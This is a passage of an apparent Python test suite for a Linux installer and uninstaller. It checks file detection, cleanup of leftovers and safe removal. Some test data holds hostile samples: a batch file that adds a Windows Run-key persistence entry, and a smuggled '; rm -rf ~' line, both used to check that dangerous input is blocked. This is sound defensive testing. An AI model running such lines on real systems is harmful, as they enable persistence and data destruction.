        card = inspector.inspect(str(p))
        self.assertEqual((card["kind"], card["family"], self.routes(card)), ("aab", "android", ["aab"]))
        x = make_zip(TMP / "app.xapk", {"manifest.json": "{}", "config.es.apk": b"1", "config.arm64_v8a.apk": b"2",
                                        "config.x86_64.apk": b"3", "base.apk": b"4"})
        got = [f.name for f in android.split_apks(x, TMP / "split")]
        self.assertTrue(got[0].endswith("base.apk"), got)
        self.assertEqual(len(got), 3 if android.ABI else 4, got)   # only this processor's split
        self.assertEqual(android.split_apks(make_zip(TMP / "uno.apk", {"AndroidManifest.xml": b"\0"}), TMP / "split"), [])

    def test_discos_y_sistemas(self):
        card = inspector.inspect(str(fake_iso(TMP / "w.iso", "Win11_24H2_Spanish_x64")))
        self.assertEqual((card["kind"], card["family"], card["extra"]["os"]), ("osimage", "system", "windows"))
        self.assertTrue(self.routes(card))
        card = inspector.inspect(str(fake_iso(TMP / "m.iso", "Linux Mint 22.3 Cinnamon 64-bit")))
        self.assertEqual((card["kind"], card["extra"]["os"]), ("osimage", "other"))
        self.assertIn("qemu", self.routes(card))
        self.assertEqual(inspector.inspect(str(fake_iso(TMP / "o.iso", "OFFICE16")))["kind"], "iso")   # a disc with a program
        (TMP / "disco.qcow2").write_bytes(b"QFI\xfb" + b"\0" * 600)
        card = inspector.inspect(str(TMP / "disco.qcow2"))
        self.assertEqual((card["kind"], card["extra"]["disk"]), ("osimage", True))

    def test_comprimidos_por_contenido(self):
        (TMP / "paquete.bin").write_bytes(inspector.SEVEN + b"\0" * 600)
        self.assertNotEqual(inspector.detect(str(TMP / "paquete.bin")), "unknown")
        t = io.BytesIO()
        with tarfile.open(fileobj=t, mode="w") as tf:
            info = tarfile.TarInfo("app/bin/app")
            info.size = 1
            tf.addfile(info, io.BytesIO(b"x"))
        (TMP / "app.dat").write_bytes(t.getvalue())
        self.assertNotEqual(inspector.detect(str(TMP / "app.dat")), "unknown")

    def test_nunca_una_maquina_virtual_sin_pedirla(self):
        for rid in links.MACHINES:   # Boxes installed itself and booted an ISO from «omnis install»
            self.assertFalse(links.automatic(core.Route(rid, "", "", "best", None)), rid)
        for name, data in (("kb2.msu", b"MSCF" + b"\0" * 600), ("sin.reg", b"REGEDIT4\r\n"), ("disco.qcow2", b"QFI\xfb" + b"\0" * 600)):
            (TMP / name).write_bytes(data)
            card = inspector.inspect(str(TMP / name))
            self.assertFalse([r.id for r in links.file_routes(card) if links.automatic(r)], name)
            with self.assertRaises(core.OmnisError):
                links.best_route_steps(card)

    def test_lo_peligroso_pide_confirmacion(self):
        p = TMP / "malo.bat"
        p.write_bytes(b"@echo off\r\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d y\r\n")
        card = inspector.inspect(str(p))
        self.assertEqual(card["trust"]["level"], "danger")
        with self.assertRaises(core.OmnisError):   # downloaded from a link: never run by itself
            core.inspect_steps(Ctx(), p, lambda c: self.fail("it ran"))
        sid = server.file_subject(p)[0]
        rid = server.view_subject(sid)["routes"][0]["id"]

        class H:
            def __init__(self, d):
                self.d = d

            def body(self):
                return self.d
        with self.assertRaises(core.OmnisError):
            server.api_install(H({"subject": sid, "route": rid}), {})

    def test_desconocido_lo_dice(self):
        (TMP / "rareza.qzx").write_bytes(b"\x01\x02\x03 nada conocido " * 20)
        card = inspector.inspect(str(TMP / "rareza.qzx"))
        self.assertEqual(card["kind"], "unknown")
        self.assertTrue(card["warnings"])

    def test_cada_tipo_tiene_via(self):
        dummy = TMP / "x.bin"
        dummy.write_bytes(b"x" * 100)
        for k in inspector.KINDS:
            if k in ("unknown", "baddisk"):
                continue
            card = {"path": str(dummy), "file": "x.bin", "kind": k, "family": inspector.FAMILY[k], "name": "Prueba", "version": "", "arch": "",
                    "description": "", "publisher": "", "size": "1", "bytes": 100, "sha256": "", "warnings": [], "icon": None, "extra": {},
                    "trust": {"level": "unknown"}}
            self.assertTrue(links.file_routes(card), k)


class TestImagenesDeDisco(unittest.TestCase):
    """The cases of base/appw: an Office .img that is no disk at all, and a disc that holds a program but no installer."""

    def setUp(self):
        self.saved = inspector.listing
        inspector._LISTS.clear()

    def tearDown(self):
        inspector.listing = self.saved
        inspector._LISTS.clear()

    def test_imagen_danada(self):
        f = TMP / "ProPlus.img"
        f.write_bytes(os.urandom(70_000))
        card = inspector.inspect(str(f))
        self.assertEqual(card["kind"], "baddisk")
        self.assertEqual(links.file_routes(card), [])       # no virtual machine for random bytes
        self.assertTrue(any("dañada" in w["es"] for w in card["warnings"]))
        f.write_bytes(b"\0" * 510 + b"\x55\xaa" + b"\0" * 70_000)       # a real disk has a partition table
        self.assertEqual(inspector.inspect(str(f))["kind"], "osimage")

    def test_disco_udf_con_y_sin_instalador(self):
        f = TMP / "Programa.iso"
        f.write_bytes(b"\0" * 70_000)                      # no ISO 9660 part: only 7-Zip can read it (UDF)
        inspector.listing = lambda p, limit=4000: ["Office/Data/x.cab", "setup.exe"]
        card = inspector.inspect(str(f))
        self.assertEqual((card["kind"], card["extra"]["setup"]), ("iso", "setup.exe"))
        self.assertFalse(links.file_routes(card)[0].why)
        inspector._LISTS.clear()
        inspector.listing = lambda p, limit=4000: ["1/Application/sniffer.exe", "1/Application/Photoshop.exe", "Photoshop-Core_x64.pimx"]
        card = inspector.inspect(str(f).replace("Programa", "Programa"))
        self.assertIsNone(card["extra"]["setup"])
        self.assertTrue(links.file_routes(card)[0].why)    # said before unpacking gigabytes
        self.assertTrue(any("instalador" in w["es"] for w in card["warnings"]))

    def test_disco_de_office(self):
        f = TMP / "ProPlus2024Retail.img"
        f.write_bytes(b"\0" * 70_000)
        inspector.listing = lambda p, limit=4000: ["Office", "Office/Data/16.0.17928.20148/i640.cab", "Setup.exe"]
        card = inspector.inspect(str(f))
        self.assertEqual((card["kind"], card["name"], card["version"]), ("iso", "Microsoft Office", "16.0.17928.20148"))
        ids = [r.id for r in links.file_routes(card)]
        self.assertLess(ids.index("office-wine"), ids.index("wine"))   # the tested Office recipe comes before the disc


# --------------------------------------------------------------------------- uninstaller
class TestDesinstalador(unittest.TestCase):
    """Everything in a fake home folder: no file, package or menu entry of the user is touched."""

    def setUp(self):
        self.home = TMP / "fakehome"
        shutil.rmtree(self.home, ignore_errors=True)
        self.home.mkdir()
        self.menu = self.home / ".local/share/applications"
        self.menu.mkdir(parents=True)
        self.saved = {k: getattr(uninstaller, k) for k in ("HOME", "MENU", "SYSTEM_MENUS", "flatpaks", "snaps", "simulate", "pkg_info", "find")}
        self.saved_owners, self.saved_inventory = uninstaller.owners, uninstaller.inventory
        uninstaller.HOME, uninstaller.MENU, uninstaller.SYSTEM_MENUS = self.home, self.menu, []
        uninstaller.flatpaks = uninstaller.snaps = lambda: []
        uninstaller.forget()

    def tearDown(self):
        for k, v in self.saved.items():
            setattr(uninstaller, k, v)
        uninstaller.forget()

    def mk(self, rel, data=b"x"):
        p = self.home / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data)
        return p

    def entry(self, name, **kv):
        body = "[Desktop Entry]\nType=Application\n" + "".join(f"{k}={v}\n" for k, v in kv.items())
        return self.mk(f".local/share/applications/{name}.desktop", body.encode())

    def test_restos_y_compartidos(self):
        for rel in (".config/FooApp/a", ".cache/fooapp/b", ".local/share/fooapp/c", ".var/app/org.foo.FooApp/d", ".ssh/id", ".config/gtk-3.0/x",
                    ".config/Shared/s", ".config/foo/short", ".fooapp/rc"):
            self.mk(rel)
        self.entry("fooapp-autostart", Exec="fooapp --tray").rename(self.home / ".local/share/applications/x.desktop")
        (self.home / ".config/autostart").mkdir()
        (self.home / ".config/autostart/fooapp.desktop").write_text("[Desktop Entry]\nExec=/usr/bin/fooapp\n")
        big = self.home / ".local/share/FooApp-big"
        big.mkdir()
        with open(big / "disk.img", "wb") as f:      # sparse: 600 MB on paper, nothing in RAM
            f.truncate(600_000_000)
        it = uninstaller.item("pc", "flatpak:org.foo.FooApp", "FooApp", "flatpak", "1", None,
                              keys=uninstaller.keys_of("org.foo.FooApp", "FooApp", "shared", "FooApp-big"), ref="org.foo.FooApp")
        left = {Path(x["path"]).relative_to(self.home).as_posix(): x for x in uninstaller.leftovers(it, others={"shared"})}
        for rel in (".config/FooApp", ".cache/fooapp", ".local/share/fooapp", ".var/app/org.foo.FooApp", ".fooapp", ".config/autostart/fooapp.desktop"):
            self.assertIn(rel, left)
            self.assertTrue(left[rel]["checked"], rel)
        for rel in (".ssh", ".config/gtk-3.0", ".config/foo", ".local/share/applications/x.desktop"):
            self.assertNotIn(rel, left)
        self.assertTrue(left[".config/Shared"]["shared"])
        self.assertFalse(left[".config/Shared"]["checked"])
        self.assertFalse(left[".local/share/FooApp-big"]["checked"])     # very big: offered, not ticked

    def test_carpeta_del_programa(self):
        self.mk("Documentos/proyectos/run.sh")
        self.mk("Apps/CoolApp/bin/coolapp")
        base = dict(group="pc", kind="menu", version="", description=None)
        a = uninstaller.item(base["group"], "menu:a", "Mi Herramienta", "menu", keys=uninstaller.keys_of("mitool", "Mi Herramienta"),
                             real=str(self.home / "Documentos/proyectos/run.sh"), main=[], root=False)
        left = uninstaller.leftovers(a)
        self.assertEqual([x["path"] for x in left], [str(self.home / "Documentos/proyectos/run.sh")])   # never the folder of projects
        self.assertFalse(left[0]["checked"])
        b = uninstaller.item("pc", "menu:b", "CoolApp", "menu", keys=uninstaller.keys_of("coolapp"),
                             real=str(self.home / "Apps/CoolApp/bin/coolapp"), main=[], root=False)
        left = uninstaller.leftovers(b)
        self.assertEqual([x["path"] for x in left], [str(self.home / "Apps/CoolApp")])
        self.assertTrue(left[0]["checked"])

    def test_restos_del_sistema(self):
        it = uninstaller.item("pc", "menu:j", "Jiggles", "menu", keys=["jiggles"], real="/usr/local/bin/jiggles", main=[], root=False)
        uninstaller.owners = lambda paths: {}
        try:
            real_exists = Path.exists
            Path.exists = lambda self: str(self) == "/usr/local/bin/jiggles" or real_exists(self)
            left = uninstaller.leftovers(it)
        finally:
            Path.exists = real_exists
            uninstaller.owners = self.saved_owners
        self.assertEqual([(x["path"], x["root"], x["checked"]) for x in left], [("/usr/local/bin/jiggles", True, False)])
        uninstaller.find = lambda iid: it
        uninstaller.inventory = lambda fresh=False: {"omnis": [], "pc": [it]}
        try:
            v = uninstaller.preview("menu:j")
            v["leftovers"] = left
            uninstaller.PREVIEWS[v["token"]]["left"] = {"0": left[0]}
            _n, steps = uninstaller.run(v["token"], ["0"])
        finally:
            uninstaller.inventory = self.saved_inventory
        self.assertEqual(steps[0].root, [["rm", "-rf", "--one-file-system", "--", "/usr/local/bin/jiggles"]])   # with the password, ticked only

    def test_papelera(self):
        f = self.mk(".config/viejo/ajustes.conf")
        uninstaller.trash(f.parent)
        self.assertFalse(f.parent.exists())
        self.assertTrue((self.home / ".local/share/Trash/files/viejo/ajustes.conf").exists())
        info = (self.home / ".local/share/Trash/info/viejo.trashinfo").read_text()
        self.assertIn("Path=" + str(self.home / ".config/viejo").replace(" ", "%20"), info)
        self.mk(".config/viejo/otra")
        uninstaller.trash(self.home / ".config/viejo")                      # same name twice: both kept
        self.assertTrue((self.home / ".local/share/Trash/files/viejo.2/otra").exists())
        for bad in ("/etc/hostname", str(self.home), str(self.home / "..")):
            with self.assertRaises(core.OmnisError):
                uninstaller.trash(bad)

    def test_simular_con_pacman(self):
        fake = TMP / "fakebin"
        fake.mkdir(exist_ok=True)
        (fake / "pacman").write_text("#!/bin/sh\ncase \"$*\" in *-Rnsp*) echo \"error: '--nosave' and '--print' may not be used together\" >&2; exit 1;; esac\n"
                                     "[ \"$2\" = fails ] && exit 1\necho jq oniguruma\n")
        (fake / "pacman").chmod(0o755)
        saved_pm, saved_path = uninstaller.pm, os.environ["PATH"]
        uninstaller.pm = lambda: type("P", (), {"name": "pacman"})()
        os.environ["PATH"] = f"{fake}:{saved_path}"
        try:
            self.assertEqual(uninstaller.simulate(["jq"]), (["jq", "oniguruma"], True))   # pacman 7 refuses -Rnsp: «nothing to remove» was a lie
            (fake / "pacman").write_text("#!/bin/sh\nexit 1\n")
            self.assertEqual(uninstaller.simulate(["jq"]), (["jq"], False))               # it could not simulate: say so, do not block
        finally:
            uninstaller.pm, os.environ["PATH"] = saved_pm, saved_path

    def test_runtimes_de_flatpak_se_van_con_la_app(self):
        """GNOME Boxes brought GNOME Platform 50 and 6 more: they must leave with it, and the person's own never."""
        fake, state = TMP / "fakeflatpak", TMP / "fakeflatpak/state"
        fake.mkdir(exist_ok=True)
        state.write_text("org.persona.Old/x86_64/1\n")   # the person's: unused, but not Omnis's to remove
        (fake / "flatpak").write_text(f"""#!/bin/sh
S={state}
case "$*" in
  "list --user --runtime --columns=ref") cat "$S";;
  "uninstall --user --unused") grep -q gnome "$S" && printf ' 1.\\t   \\torg.gnome.Platform\\t50\\tr\\n'
                               printf ' 2.\\t   \\torg.persona.Old\\t1\\tr\\n\\nProceed with these changes to the user installation? [Y/n]: ';;
  "uninstall --user -y --noninteractive "*) grep -v "^$5\\$" "$S" > "$S.n"; mv "$S.n" "$S";;
  install" "*fails*) echo org.gnome.Platform/x86_64/50 >> "$S"; exit 1;;
  install" "*) echo org.gnome.Platform/x86_64/50 >> "$S";;
esac
""")
        (fake / "flatpak").chmod(0o755)
        saved_path, saved_file = os.environ["PATH"], linux.BROUGHT
        os.environ["PATH"], linux.BROUGHT = f"{fake}:{saved_path}", TMP / "brought.json"
        try:
            job = core.Job(core.T("x", "x"), [linux.flatpak_get(core.T("x", "x"), ["flatpak", "install", "--user", "-y", "flathub", "org.gnome.Boxes"])])
            job.execute()
            self.assertEqual((job.state, linux.brought()), ("done", {"org.gnome.Platform/x86_64/50"}))
            job = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=linux.drop_unused_runtimes)])
            job.execute()
            self.assertEqual((job.state, state.read_text(), linux.brought()), ("done", "org.persona.Old/x86_64/1\n", set()))
            job = core.Job(core.T("x", "x"), [linux.flatpak_get(core.T("x", "x"), ["flatpak", "install", "--user", "-y", "flathub", "fails"])])
            job.execute()   # a failed install takes back what it brought
            self.assertEqual((job.state, state.read_text(), linux.brought()), ("failed", "org.persona.Old/x86_64/1\n", set()))
        finally:
            os.environ["PATH"], linux.BROUGHT = saved_path, saved_file

    def test_waydroid_se_va_entero(self):
        """Removing Android takes back what Omnis added (packages, images, repository) and never what was there before."""
        cmds = android.waydroid_purge_cmds({"repo": True, "images": True}, ["waydroid", "cage", "lxc"])
        flat = [" ".join(c) for c in cmds]
        self.assertIn(" ".join([*system.pm().t["remove"], "waydroid", "cage", "lxc"]), flat)
        self.assertIn("rm -rf --one-file-system /var/lib/waydroid", flat)
        self.assertIn(f"rm -f {android.WAYDROID_KEY} {android.WAYDROID_LIST}", flat)
        self.assertTrue(any("chown -hR" in x and f"{os.getuid()}:{os.getgid()}" in x for x in flat))   # Android's files can go to the Trash
        self.assertEqual(android.waydroid_purge_cmds({}, []), [])   # the person's own Waydroid: nothing as root
        # a package installed later needs «b»: «b» stays, the rest goes
        ran, saved = [], (uninstaller.installed_packages, uninstaller.simulate, system.pm)
        uninstaller.installed_packages = lambda: {"a", "b", "otra"}
        uninstaller.simulate = lambda pkgs, orphans=False: ((["a", "b", "nueva"] if len(pkgs) > 1 else ["b", "nueva"] if pkgs == ["b"] else pkgs), True)
        android.pm = system.pm = lambda: type("P", (), {"name": "apt", "t": {"remove": ["apt-get", "purge", "-y"]}})()
        ctx = type("C", (), {"terminal": False, "run": lambda self, argv, **k: ran.append(argv), "log": lambda self, x: None})()
        try:
            android.waydroid_purge(ctx, {"pkgs": ["a", "b", "ya-no-esta"], "images": True})
        finally:
            uninstaller.installed_packages, uninstaller.simulate, system.pm = saved
            android.pm = saved[2]
        script = ran[0][-1]
        self.assertIn("apt-get purge -y a &&", script)
        self.assertNotIn(" b ", script)
        # each Android app has its own line, and they all leave with Android
        core.Registry.put("waydroid", name="Android (Waydroid)", kind="waydroid", launch=["x"], paths=[], pkgs=[], repo=False, images=False)
        core.Registry.put("waydroid.org.ejemplo", name="Ejemplo", kind="waydroid-app", pkg="org.ejemplo", launch=["x"], paths=[])
        steps = android.uninstall(core.Registry.all()["waydroid.org.ejemplo"])
        self.assertEqual(steps[0].preview(), "waydroid app remove org.ejemplo")
        steps = android.uninstall(core.Registry.all()["waydroid"])
        self.assertFalse([x for x in steps if x.root])   # nothing of the system was Omnis's
        job = core.Job(core.T("x", "x"), [x for x in steps if x.fn])
        job.execute()
        self.assertFalse([k for k in core.Registry.all() if k.startswith("waydroid")])

    def test_darling_con_todos_sus_paquetes(self):
        """Only the 1 KB «darling» package was given to apt: its dependencies are in the same zip, not in any repository."""
        import apple
        deps = {"darling": "darling-cli, darling-gui", "darling-cli": "libc6 (>= 2.2.5), darling-core",
                "darling-gui": "libgl1, libglu1-mesa | libglu1, darling-core", "darling-core": "libc6 (>= 2.38)",
                "darling-extra": "darling, darling-jsc", "darling-jsc": "darling-core"}
        debs = [Path(f"/x/{n}_1~noble_amd64.deb") for n in deps]
        fake = lambda argv, **kw: argv[2].split("/")[-1].split("_")[0] if argv[3] == "Package" else deps[argv[2].split("/")[-1].split("_")[0]]
        from unittest import mock
        with mock.patch.object(apple, "out", fake):
            got = sorted(p.name.split("_")[0] for p in apple.deb_closure(debs))
        self.assertEqual(got, ["darling", "darling-cli", "darling-core", "darling-gui"])

    def test_darling_se_va_con_sus_apps(self):
        """Darling was installed as root and never noted: it could not be removed."""
        import apple
        d = core.APPS / "mac.hola"
        d.mkdir(parents=True, exist_ok=True)
        core.Registry.put("darling", name="macOS (Darling)", kind="darling", launch=["darling", "shell"], paths=[], pkgs=["darling"])
        core.Registry.put("mac.hola", name="Hola", kind="mac", launch=None, paths=[str(d)])
        saved, apple.PREFIX = apple.PREFIX, self.home / ".darling"   # never the real one
        self.addCleanup(setattr, apple, "PREFIX", saved)
        (apple.PREFIX / "Users/yo").mkdir(parents=True, exist_ok=True)
        steps = apple.uninstall(core.Registry.all()["darling"])
        shown = " ".join(x.preview() for x in steps)
        for cmd in (" ".join([*system.pm().t["remove"], "darling"]), ".darling.workdir", "umount -l /dev/shm", "chown -hR"):
            self.assertIn(cmd, shown)   # Darling leaves a /dev/shm on top of Linux's each time it starts
        last = core.Step(core.T("x", "x"), fn=lambda ctx: setattr(ctx, "result", {"message": core.T("Quitada.", "Removed.")}))
        job = core.Job(core.T("x", "x"), [x for x in steps if x.fn and not x.root] + [last])   # a later step writes the message
        with unittest.mock.patch.object(apple, "shm_layers", lambda: 3):
            job.execute()
        self.assertEqual((job.state, d.exists(), [k for k in core.Registry.all() if k in ("darling", "mac.hola")]), ("done", False, []))
        self.assertTrue(job.result["message"]["es"].startswith("Quitada. Reinicia el PC"))   # the warning is not lost
        self.assertFalse(apple.PREFIX.exists())
        self.assertTrue((self.home / ".local/share/Trash/files/.darling/Users/yo").is_dir())   # your macOS files: to the Trash

    def test_pkg_de_mac_dentro_de_darling(self):
        """A .pkg left its files in ~/.darling with nothing noted. Only what it added is noted, never the base of macOS."""
        import apple
        saved = apple.PREFIX, apple.LOWER
        apple.PREFIX, apple.LOWER = TMP / "darling-prefix", TMP / "darling-lower"
        try:
            for d in (apple.LOWER / "usr/local", apple.LOWER / "private/var/db", apple.PREFIX / "usr/local"):
                d.mkdir(parents=True, exist_ok=True)
            before = apple.prefix_files()
            for f in ("usr/local/bin/pandoc", "usr/local/share/man/man1/pandoc.1", "private/var/db/receipts/pandoc.bom", "private/var/log/install.log"):
                (apple.PREFIX / f).parent.mkdir(parents=True, exist_ok=True)
                (apple.PREFIX / f).write_text("x")
            got = apple.added(before, apple.prefix_files())
            self.assertEqual(got, ["private/var/db/receipts", "usr/local/bin", "usr/local/share"])
            (TMP / "fuera-de-darling").write_text("x")
            core.Registry.put("mac.pandoc", name="pandoc", kind="mac", launch=["darling", "shell"], paths=[], darling=got + ["../fuera-de-darling"])
            job = core.Job(core.T("x", "x"), [x for x in apple.uninstall(core.Registry.all()["mac.pandoc"]) if x.fn])
            job.execute()
            self.assertEqual(job.state, "done")
            self.assertEqual(sorted(apple.prefix_files()), ["private", "private/var", "private/var/db", "private/var/log", "private/var/log/install.log",
                                                            "usr", "usr/local"])
            self.assertTrue((TMP / "fuera-de-darling").exists())   # never outside Darling's folder
            self.assertNotIn("mac.pandoc", core.Registry.all())
        finally:
            apple.PREFIX, apple.LOWER = saved

    def test_capas_de_dev_shm_de_darling(self):
        """Each start of Darling covers Linux's /dev/shm: its layers go, but never one where other programs keep files."""
        import apple
        if subprocess.run(["unshare", "-rm", "true"], capture_output=True).returncode:
            self.skipTest("sin espacios de nombres de usuario")
        probe = ('n0=$(grep -c " /dev/shm " /proc/self/mountinfo); mount -t tmpfs t /dev/shm && echo x > /dev/shm/otro && '
                 'mount -t tmpfs t /dev/shm && echo 1 > /dev/shm/com.apple.AppleDatabaseChanged && "$@"; '
                 'echo $(( $(grep -c " /dev/shm " /proc/self/mountinfo) - n0 )) $(ls /dev/shm)')
        r = subprocess.run(["unshare", "-rm", "sh", "-c", probe, "x", *apple.SHM_LAYERS], capture_output=True, text=True)
        self.assertEqual(r.stdout.split(), ["1", "otro"])   # Darling's layer went; the one with «otro» stays (restart)

    def test_boxes_abre_su_asistente(self):
        """Boxes started with the ISO showed its welcome page, not the assistant: it starts first, then gets the file."""
        import windows
        iso = TMP / "alpine.iso"
        iso.write_bytes(b"x")
        calls, bus = [], iter(["(false,)", "(false,)", "(true,)"])
        with unittest.mock.patch.object(windows, "launch", lambda argv, *a: calls.append(argv)), \
                unittest.mock.patch.object(windows, "out", lambda argv, **kw: windows.BOXES if argv[0] == "flatpak" else calls.append("bus") or next(bus)), \
                unittest.mock.patch.object(windows, "keep_media", lambda card, d: card["path"]), \
                unittest.mock.patch.object(windows.time, "sleep", lambda s: None):
            step = [x for x in windows.boxes_steps({"name": "alpine", "path": str(iso)}) if x.fn][-1]
            job = core.Job(core.T("x", "x"), [step])
            job.execute()
        self.assertEqual(job.state, "done")
        self.assertEqual(calls[0], ["flatpak", "run", windows.BOXES])
        self.assertEqual(calls[1:4], ["bus"] * 3)
        self.assertEqual(calls[4][-3:], ["@@", str(iso), "@@"])

    def test_flatpak_se_va_con_sus_documentos(self):
        """The ISO handed to Boxes (and the .apk to APK Starter) stayed in the document portal after the app was gone."""
        import linux
        docs = {"e13690ed": "(b'/x/alpine.iso', {'org.gnome.Boxes': ['read', 'write', 'grant-permissions']})",
                "aa11bb22": "(b\"/x/a{'org.evil': [\", {'org.gnome.Boxes': ['read'], 'org.mozilla.firefox': ['read']})",
                "cfa299bf": "(b'/x/manifest.json', {'org.mozilla.firefox': ['read']})"}
        listing = "e13690ed\t/run/user/1000/doc/e13690ed/alpine.iso\torg.gnome.Boxes\naa11bb22\t/x\torg.gnome.Boxes\n" \
                  "cfa299bf\t/run/user/1000/doc/cfa299bf/manifest.json\torg.mozilla.firefox\n; rm -rf ~\torg.gnome.Boxes\n"
        ran = []
        fake = type("Ctx", (), {"run": lambda self, argv, **kw: ran.append(argv)})()
        with unittest.mock.patch.object(linux, "out", lambda argv, **kw: listing if argv[1] == "documents" else docs[argv[-1]]):
            linux.drop_documents(fake, "app/org.gnome.Boxes/x86_64/stable")
        self.assertEqual(ran[0][-2:], ["org.freedesktop.portal.Documents.Delete", "e13690ed"])   # only Boxes had it: it goes
        self.assertEqual(ran[1][-4:-1], ["org.freedesktop.portal.Documents.RevokePermissions", "aa11bb22", "org.gnome.Boxes"])   # shared: only Boxes loses it
        self.assertEqual(len(ran), 2)   # Firefox's document and a line that is not a document id stay as they are
        steps = linux.uninstall({"id": "flatpak.org.gnome.Boxes", "name": "Boxes", "kind": "flatpak", "ref": "org.gnome.Boxes", "paths": []})
        self.assertIn("drop_documents", [n for x in steps if x.fn for n in x.fn.__code__.co_names])

    def test_orden_que_deja_un_servicio(self):
        """darlingserver kept Omnis' pipe open: the job waited forever after the command had ended. And a file can be fed in."""
        f = TMP / "entrada.txt"
        f.write_text("hola desde la entrada\n")
        job, t = core.Job(core.T("x", "x"), []), time.time()
        job.run(["sh", "-c", "cat; sleep 8 &"], stdin=f)
        self.assertLess(time.time() - t, 5)
        self.assertIn("hola desde la entrada", job.lines)

    def test_restos_de_waydroid(self):
        """Android's own menu entries and its data are leftovers of Waydroid, also while its package is still there."""
        self.mk(".local/share/applications/waydroid.com.android.contacts.desktop", b"[Desktop Entry]\nExec=waydroid app launch com.android.contacts\n")
        self.mk(".local/share/waydroid/data/x")
        core.Registry.put("waydroid", name="Android (Waydroid)", kind="waydroid", launch=["x"], paths=[], pkgs=["waydroid"], repo=False, images=False)
        it = uninstaller.item("omnis", "omnis:waydroid", "Android (Waydroid)", "waydroid", "", None, keys=uninstaller.keys_of("Android (Waydroid)", "waydroid"))
        pc = uninstaller.item("pc", "pkg:waydroid", "waydroid", "pkg", "1", None, keys=uninstaller.keys_of("waydroid"), pkg="waydroid")
        uninstaller.inventory = lambda fresh=False: {"omnis": [it], "pc": [pc]}
        uninstaller.find = lambda iid: it
        try:
            v = uninstaller.preview("omnis:waydroid")
        finally:
            uninstaller.inventory = self.saved_inventory
            core.Registry.drop("waydroid")
        left = {Path(x["path"]).relative_to(self.home).as_posix(): x["checked"] for x in v["leftovers"]}
        self.assertEqual(left, {".local/share/waydroid": True, ".local/share/applications/waydroid.com.android.contacts.desktop": True})

    def test_paquetes_instalados_sin_espacios(self):
        """«ii  jq» gave « jq»: the store never marked apt packages as installed, and Waydroid's could not be removed."""
        fake = TMP / "fakedpkg"
        fake.mkdir(exist_ok=True)
        (fake / "dpkg-query").write_text("#!/bin/sh\nprintf 'ii  jq\\nrc  viejo\\nii  libc6:amd64\\n'\n")
        (fake / "dpkg-query").chmod(0o755)
        saved_pm, saved_path = uninstaller.pm, os.environ["PATH"]
        uninstaller.pm = lambda: type("P", (), {"name": "apt"})()
        os.environ["PATH"] = f"{fake}:{saved_path}"
        try:
            self.assertEqual(uninstaller.installed_packages(), {"jq", "libc6"})
        finally:
            uninstaller.pm, os.environ["PATH"] = saved_pm, saved_path

    @unittest.skipUnless((ROOT / ".git").is_dir() and shutil.which("git"), "git")
    def test_nada_de_la_ia_en_git(self):
        """The author's local notes and tools are never published: not now, not in the history."""
        private = re.compile(r"(^|/)(CLAUDE\.md|AGENTS\.md|PETICIONES\.md|CHAT\.md|chat-archivo|\.claude/|graphify|\.graphifyignore|repo/|actualizar-herramientas)", re.I)
        git = lambda *a: subprocess.run(["git", "-C", str(ROOT), *a], capture_output=True, text=True).stdout.splitlines()
        self.assertEqual([f for f in git("ls-files") if private.search(f)], [])
        self.assertEqual(sorted({f for f in git("log", "--all", "--name-only", "--format=") if private.search(f)}), [])
        self.assertEqual([m for m in git("log", "--all", "--format=%an %ae %cn %ce %B") if re.search(r"claude|anthropic|co-authored", m, re.I)], [])
        words = re.compile(r"claude|graphify|ponytail|anthropic|PETICIONES\.md|CHAT\.md|AGENTS\.md", re.I)   # «peticiones» alone is a Spanish word
        leaks = [f for f in git("ls-files") if f != "tests/test_omnis.py" and not f.endswith(".png") and words.search((ROOT / f).read_text("utf-8", "replace"))]
        self.assertEqual(leaks, [])
        self.assertEqual([x for x in git("log", "--all", "-p", "--format=", "--", ".gitignore") if words.search(x)], [])   # nor in old versions
        here = [f for f in ("CLAUDE.md", "PETICIONES.md", "docs/CHAT.md", ".claude") if (ROOT / f).exists()]   # ignored without naming them anywhere public
        self.assertEqual([f for f in here if subprocess.run(["git", "-C", str(ROOT), "check-ignore", "-q", f]).returncode], [])

    def test_quitar_omnis_como_si_nunca(self):
        """install.sh, an app, Omnis as the default for .deb… and «install.sh --remove» leaves the home folder as it was."""
        home = Path(tempfile.mkdtemp(prefix="casa-", dir=TMP))
        (home / ".config").mkdir()
        mime = "[Default Applications]\ntext/plain=xed.desktop\napplication/vnd.debian.binary-package=gdebi.desktop;\n"
        (home / ".config/mimeapps.list").write_text(mime)
        before = sorted(str(p.relative_to(home)) for p in home.rglob("*"))
        env = {"HOME": str(home), "PATH": "/usr/bin:/bin", "LANG": "C.UTF-8", "PYTHONDONTWRITEBYTECODE": "1", "TMPDIR": str(TMP)}
        run = lambda *a: subprocess.run(list(a), env=env, cwd=ROOT, stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=300)
        src = TMP / "hola-src/hola/bin"
        src.mkdir(parents=True, exist_ok=True)
        (src / "hola").write_text("#!/bin/sh\necho hola\n")
        (src / "hola").chmod(0o755)
        with tarfile.open(TMP / "hola-1.0.tar.gz", "w:gz") as tf:
            tf.add(TMP / "hola-src/hola", "hola")
        self.assertEqual(run("sh", "install.sh").returncode, 0)
        p = run(sys.executable, "bin/omnis", "install", str(TMP / "hola-1.0.tar.gz"))
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertTrue((home / ".local/share/applications/omnis.desktop").exists())
        (home / ".config/mimeapps.list").write_text(mime.replace("gdebi.desktop;", "omnis.desktop;gdebi.desktop;") + "application/x-rpm=omnis.desktop\n")
        self.assertNotEqual(run(sys.executable, "bin/omnis", "setup", "--remove").returncode, 0)   # without --yes it asks, and changes nothing
        self.assertTrue((home / ".local/share/applications/omnis.desktop").exists())
        p = run("sh", "install.sh", "--remove", "--yes")
        self.assertEqual(p.returncode, 0, p.stdout + p.stderr)
        self.assertEqual(sorted(str(p.relative_to(home)) for p in home.rglob("*")), before)
        self.assertEqual((home / ".config/mimeapps.list").read_text(), mime)

    def test_ventana_nunca_vacia(self):
        """With NVIDIA 470 the window stayed empty: WebKit's DMA-BUF drawing is off before WebKit is loaded."""
        src = (ROOT / "backend/window.py").read_text()
        self.assertLess(src.index('os.environ.setdefault("WEBKIT_DISABLE_DMABUF_RENDERER", "1")'), src.index("from gi import"))

